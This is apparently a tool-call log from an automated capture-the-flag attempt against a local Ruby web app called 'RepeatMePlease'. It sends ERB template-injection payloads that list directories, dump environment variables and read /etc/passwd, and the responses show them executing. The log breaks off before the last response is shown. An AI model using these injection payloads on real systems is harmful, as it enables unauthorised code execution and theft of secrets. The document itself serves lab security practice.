# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: erb_read_probe_with_number
- **Call ID**: 3KtvyAUkqNk4W66UMhdmotO1wcm

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 2
delay-seconds: 0
https: auto
max-body-size: 4096
method: POST
packet: |-
    POST {{PATH}} HTTP/1.1
    Host: 127.0.0.1:4567
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    number=2
paths: |-
    /generate?sentence=%3C%25%3D%20Dir.pwd%20%25%3E
    /generate?sentence=%3C%25%3D%20Dir.entries(%27.%27).join(%27%7C%27)%20%25%3E
    /generate?sentence=%3C%25%3D%20ENV.to_a.join(%27%7C%27)%20%25%3E
    /generate?sentence=%3C%25%3D%20File.read(%27%2Fetc%2Fpasswd%27)%20%25%3E
redirect-times: 3
regexp-match: (flag|FLAG|49|error|Error|root:|Generated|usr|PATH)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 2, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/4] /generate?sentence=%3C%25%3D%20Dir.entries(%27.%27).join(%27%7C%27)%20%25%3E -> Status: 200, Size: 1905 bytes
[info] [1/4] /generate?sentence=%3C%25%3D%20Dir.pwd%20%25%3E -> Status: 200, Size: 1809 bytes
[info] [3/4] /generate?sentence=%3C%25%3D%20ENV.to_a.join(%27%7C%27)%20%25%3E -> Status: 200, Size: 2547 bytes
[info] [4/4] /generate?sentence=%3C%25%3D%20File.read(%27%2Fetc%2Fpasswd%27)%20%25%3E -> Status: 200, Size: 3645 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Request #2: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #2: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #2: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #1: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #3: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Request #4: Found regexp '(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4151461692.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /generate?sentence=%3C%25%3D%20Dir.entries(%27.%27).join(%27%7C%27)%20%25%3E
Status: 200
Size: 1905 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 1905

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 2 times
            </div>
            <div class="card-body">
              
                <p>.|..|flag.txt|Dockerfile|Gemfile.lock|app.rb|Gemfile</p>
                <hr>
              
                <p>.|..|flag.txt|Dockerfile|Gemfile.lock|app.rb|Gemfile</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  35 |         <div class="col-md-6 offset-md-3">
  36 |           <div class="card">
  37 |             <div class="card-header">
  38 >               Generated your sentence for 2 times
                      ^~~~~~~~~~                        
  39 |             </div>
  40 |             <div class="card-body">
  41 |               


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>.|..|flag.txt|Dockerfile|Gemfile.lock|app.rb|Gemfile</p>
                                ^~~~~                                             
  43 |                 <hr>
  44 |               
  45 |                 <p>.|..|flag.txt|Dockerfile|Gemfile.lock|app.rb|Gemfile</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>.|..|flag.txt|Dockerfile|Gemfile.lock|app.rb|Gemfile</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>.|..|flag.txt|Dockerfile|Gemfile.lock|app.rb|Gemfile</p>
                                ^~~~~                                             
  46 |                 <hr>
  47 |               
  48 |             </div>


--- Request #1 ---
Path: /generate?sentence=%3C%25%3D%20Dir.pwd%20%25%3E
Status: 200
Size: 1809 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 1809

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 2 times
            </div>
            <div class="card-body">
              
                <p>/app</p>
                <hr>
              
                <p>/app</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  35 |         <div class="col-md-6 offset-md-3">
  36 |           <div class="card">
  37 |             <div class="card-header">
  38 >               Generated your sentence for 2 times
                      ^~~~~~~~~~                        
  39 |             </div>
  40 |             <div class="card-body">
  41 |               


--- Request #3 ---
Path: /generate?sentence=%3C%25%3D%20ENV.to_a.join(%27%7C%27)%20%25%3E
Status: 200
Size: 2547 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 2547

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 2 times
            </div>
            <div class="card-body">
              
                <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                <hr>
              
                <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  35 |         <div class="col-md-6 offset-md-3">
  36 |           <div class="card">
  37 |             <div class="card-header">
  38 >               Generated your sentence for 2 times
                      ^~~~~~~~~~                        
  39 |             </div>
  40 |             <div class="card-body">
  41 |               


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                           ^~~~~                                                                                                                                                                                                                                                                                                                                                                                   
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                 ^~~~                                                                                                                                                                                                                                                                                                                                                                              
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                       ^~~~                                                                                                                                                                                                                                                                                                                                                        
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                       ^~~~                                                                                                                                                                                                                                                                                                                                        
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                      ^~~~                                                                                                                                                                                                                                                                                                                         
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                                ^~~~                                                                                                                                                                                                                                                                                                               
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                                                                                                                                                                                                                        ^~~~                                                                                                                       
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                                                                                                                                                                                                                                                                                          ^~~~                                                     
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                                                                                                                                                                                                                                                                                                           ^~~~~                                   
  43 |                 <hr>
  44 |               
  45 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
